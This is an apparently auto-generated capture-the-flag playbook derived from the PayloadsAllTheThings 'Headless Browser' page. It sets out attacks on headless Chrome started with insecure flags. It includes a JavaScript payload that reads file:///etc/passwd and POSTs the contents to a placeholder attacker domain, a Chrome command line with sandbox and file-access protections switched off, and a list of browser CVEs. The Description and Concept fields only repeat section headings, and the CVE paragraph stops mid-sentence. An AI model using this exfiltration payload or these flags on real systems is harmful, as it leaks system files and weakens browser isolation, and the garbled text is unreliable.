# Headless Browser

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B14F11983DA3D452`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Headless Browser/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Headless%20Browser/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Headless Commands Local File Read Remote Debugging Port Network Port Scanning DNS Rebinding CVE References

## Concept

Headless Commands Local File Read Remote Debugging Port Network Port Scanning DNS Rebinding CVE References

## Objective

Reproduce the documented solution for Headless Browser and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Insecure Flags
- Insecure Flags (command 2)
- CVE

## Tools

python, file

## Phases

### flag_recovery: Insecure Flags

If the target is launched with the --allow-file-access option Since the file access is allowed, an atacker can create and expose an HTML file which captures the content of the /etc/passwd file.

```bash
google-chrome-stable --disable-gpu --headless=new --no-sandbox --no-first-run --disable-web-security -–allow-file-access-from-files --allow-file-access --allow-cross-origin-auth-prompt --user-data-dir
```

### flag_recovery: Insecure Flags (command 2)

If the target is launched with the --allow-file-access option Since the file access is allowed, an atacker can create and expose an HTML file which captures the content of the /etc/passwd file.

```js
async function getFlag(){
    response = await fetch("file:///etc/passwd");
    flag = await response.text();
  fetch("https://[ATTACKER.DOMAIN.TLD]/", { method: "POST", body: flag})
  };
  getFlag();
```

### analysis: CVE

Exploiting a headless browser using a known vulnerability (CVE) involves several steps, from vulnerability research to payload execution. Below is a structured breakdown of the process: Identify the headless browser with the User-Agent, then choose an exploit targeting the browser's component: V8 engine, Blink renderer, Webkit, etc. Chrome CVE: 2024-9122 - WASM type confusion due to imported tag signature subtyping, CVE-2025-5419 - Out of bounds read and write in V8 Firefox : CVE-2024-9680 - Use

```js
const browser = await puppeteer.launch({
    args: ['--no-sandbox']
});
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Headless Browser/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Headless%20Browser/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
